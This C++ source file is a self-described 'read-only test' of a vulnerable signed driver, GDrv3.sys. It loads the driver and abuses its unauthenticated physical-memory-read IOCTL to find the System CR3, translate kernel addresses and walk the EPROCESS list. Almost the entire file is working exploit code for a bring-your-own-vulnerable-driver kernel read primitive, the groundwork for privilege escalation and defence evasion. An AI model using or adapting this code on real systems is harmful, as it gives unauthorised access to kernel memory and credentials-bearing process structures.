// Compile as C++20
/* test_giov3.cpp — Safe read-only test for GDrv3.sys (\\.\GIOV3)
 * Tests IOCTL 0xC3502000 (physical memory read, NO PASSWORD).
 * Zero kernel writes. Only DeviceIoControl with read requests.
 */
#include <windows.h>
#include <winioctl.h>
#include <psapi.h>
#include <stdio.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "advapi32.lib")

#define IOCTL_PHYS_READ CTL_CODE(0xC350, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

static HANDLE g_dev = INVALID_HANDLE_VALUE;

static int read_phys(unsigned long long pa, void* buf, unsigned long size) {
    struct { unsigned long long addr; unsigned long long size; } in = { pa, size };
    DWORD ret = 0;
    return DeviceIoControl(g_dev, IOCTL_PHYS_READ, &in, sizeof(in),
                           buf, size, &ret, NULL) && ret >= size;
}

int main(int argc, char** argv) {
    printf("=== GDrv3.sys GIOV3 test (READ-ONLY, safe) ===\n\n");

    /* 1. Load + open */
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) { printf("[-] OpenSCManager: %lu\n", GetLastError()); return 1; }
    char dir[MAX_PATH]; GetModuleFileNameA(NULL, dir, MAX_PATH);
    char* s = strrchr(dir, '\\'); if (s) *(s+1) = 0;
    char path[MAX_PATH]; sprintf_s(path, "%sGDrv3.sys", dir);
    wchar_t wp[MAX_PATH]; MultiByteToWideChar(CP_ACP, 0, path, -1, wp, MAX_PATH);

    SC_HANDLE svc = CreateServiceW(scm, L"GIOV3", L"GIOV3",
        SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE, wp, NULL, NULL, NULL, NULL, NULL);
    if (!svc && GetLastError() == ERROR_SERVICE_EXISTS)
        svc = OpenServiceW(scm, L"GIOV3", SERVICE_ALL_ACCESS);
    if (!svc) { printf("[-] CreateService: %lu\n", GetLastError()); return 1; }
    if (!StartServiceW(svc, 0, NULL)) {
        DWORD e = GetLastError();
        if (e != ERROR_SERVICE_ALREADY_RUNNING && e != 183)
            printf("[!] StartService: %lu\n", e);
    }
    printf("[+] GDrv3.sys loaded\n");

    g_dev = CreateFileW(L"\\\\.\\GIOV3", GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                        OPEN_EXISTING, 0, NULL);
    if (g_dev == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open GIOV3: %lu\n", GetLastError());
        { CloseHandle(g_dev); SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm); return 1; }
    }
    printf("[+] GIOV3 device opened\n");

    /* 2. Test physical read at page 0x1000 */
    {
        unsigned char buf[16] = {};
        if (!read_phys(0x1000, buf, 16)) {
            printf("[-] IOCTL_PHYS_READ failed at 0x1000\n");
            { CloseHandle(g_dev); SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm); return 1; }
        }
        printf("[+] Physical read OK: %02X %02X %02X %02X %02X %02X %02X %02X\n",
            buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7]);
    }

    /* 3. Find System CR3 by scanning for self-referencing PML4 */
    printf("\n[*] Scanning for System CR3...\n");
    unsigned long long sys_cr3 = 0;
    {
        unsigned char page[0x1000];
        for (unsigned long long pa = 0x1000; pa < 0x1000000 && !sys_cr3; pa += 0x1000) {
            if (!read_phys(pa, page, 0x1000)) continue;
            unsigned long long* e = (unsigned long long*)page;
            for (int i = 0; i < 512; i++) {
                if (!(e[i] & 1)) continue;
                if ((e[i] & 0x000FFFFFFFFFF000ULL) == pa) {
                    sys_cr3 = pa;
                    printf("[+] System CR3 = 0x%llX (self-ref at PML4[%d])\n",
                        (unsigned long long)pa, i);
                    break;
                }
            }
        }
    }
    if (!sys_cr3) { printf("[-] CR3 not found\n"); { CloseHandle(g_dev); SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss); DeleteService(svc); CloseServiceHandle(svc); CloseServiceHandle(scm); return 1; } }

    /* 4. Find ntoskrnl and translate its VA */
    unsigned long long kbase = 0;
    { LPVOID d[1024]; DWORD n; EnumDeviceDrivers(d, sizeof(d), &n);
      for (DWORD i = 0; i < n/sizeof(LPVOID); i++) {
          char nm[256]; GetDeviceDriverBaseNameA(d[i], nm, 256);
          if (!_stricmp(nm, "ntoskrnl.exe")) { kbase = (unsigned long long)d[i]; break; }
      }
    }
    printf("[+] ntoskrnl VA = 0x%llX\n", kbase);

    /* Translate ntoskrnl VA to physical */
    auto vtp = [&](unsigned long long cr3, unsigned long long va) -> unsigned long long {
        unsigned long long pml4e = 0;
        read_phys((cr3 & ~0xFFFULL) + ((va >> 39) & 0x1FF) * 8, &pml4e, 8);
        if (!(pml4e & 1)) return 0;
        unsigned long long pdpte = 0;
        read_phys((pml4e & 0xFFFFFFFFF000ULL) + ((va >> 30) & 0x1FF) * 8, &pdpte, 8);
        if (!(pdpte & 1)) return 0;
        if (pdpte & 0x80) return (pdpte & 0xFFFFC0000000ULL) + (va & 0x3FFFFFFFULL);
        unsigned long long pde = 0;
        read_phys((pdpte & 0xFFFFFFFFF000ULL) + ((va >> 21) & 0x1FF) * 8, &pde, 8);
        if (!(pde & 1)) return 0;
        if (pde & 0x80) return (pde & 0xFFFFFFE00000ULL) + (va & 0x1FFFFFULL);
        unsigned long long pte = 0;
        read_phys((pde & 0xFFFFFFFFF000ULL) + ((va >> 12) & 0x1FF) * 8, &pte, 8);
        if (!(pte & 1)) return 0;
        return (pte & 0xFFFFFFFFF000ULL) + (va & 0xFFFULL);
    };

    unsigned long long kbase_phys = vtp(sys_cr3, kbase);
    printf("[+] ntoskrnl PA = 0x%llX\n", kbase_phys);

    /* Read MZ header from physical address */
    unsigned short mz = 0;
    read_phys(kbase_phys, &mz, 2);
    printf("[+] ntoskrnl[0:2] = 0x%04X (%s)\n", mz, mz == 0x5A4D ? "MZ OK!" : "BAD");

    /* 5. Walk process list */
    if (mz == 0x5A4D) {
        HMODULE uNt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
        if (uNt) {
            FARPROC pSys = GetProcAddress(uNt, "PsInitialSystemProcess");
            if (pSys) {
                unsigned long long off = (unsigned long long)pSys - (unsigned long long)uNt;
                unsigned long long kva = kbase + off;
                unsigned long long kpa = vtp(sys_cr3, kva);
                unsigned long long sysEproc = 0;
                read_phys(kpa, &sysEproc, 8);
                printf("[+] PsInitialSystemProcess -> 0x%llX\n", sysEproc);

                /* Try offset probing */
                int offsets[][4] = {
                    {0x448, 0x440, 0x028, 0x5A8},
                    {0x448, 0x440, 0x028, 0x5B0},
                    {0x448, 0x440, 0x028, 0x5A0},
                };
                for (int t = 0; t < 3; t++) {
                    unsigned long long head = sysEproc + offsets[t][0];
                    unsigned long long flink_pa = vtp(sys_cr3, head);
                    unsigned long long flink = 0;
                    read_phys(flink_pa, &flink, 8);

                    printf("\n  Offsets links=%X pid=%X dtb=%X name=%X:\n",
                        offsets[t][0], offsets[t][1], offsets[t][2], offsets[t][3]);

                    for (int i = 0; i < 15 && flink && flink != head; i++) {
                        unsigned long long ep = flink - offsets[t][0];
                        unsigned long pa2 = 0;
                        unsigned long long pid_pa = vtp(sys_cr3, ep + offsets[t][1]);
                        unsigned long pid = 0;
                        read_phys(pid_pa, &pid, 4);
                        char nm[16] = {};
                        unsigned long long nm_pa = vtp(sys_cr3, ep + offsets[t][3]);
                        if (nm_pa) read_phys(nm_pa, nm, 15);
                        nm[15] = 0;
                        printf("    PID %5lu  %s\n", pid, nm);

                        unsigned long long fl_pa = vtp(sys_cr3, flink);
                        if (!fl_pa) break;
                        read_phys(fl_pa, &flink, 8);
                    }
                }
            }
            FreeLibrary(uNt);
        }
    }

done:
    if (g_dev != INVALID_HANDLE_VALUE) CloseHandle(g_dev);
    if (svc) {
        SERVICE_STATUS ss; ControlService(svc, SERVICE_CONTROL_STOP, &ss);
        DeleteService(svc); CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
    return 0;
}
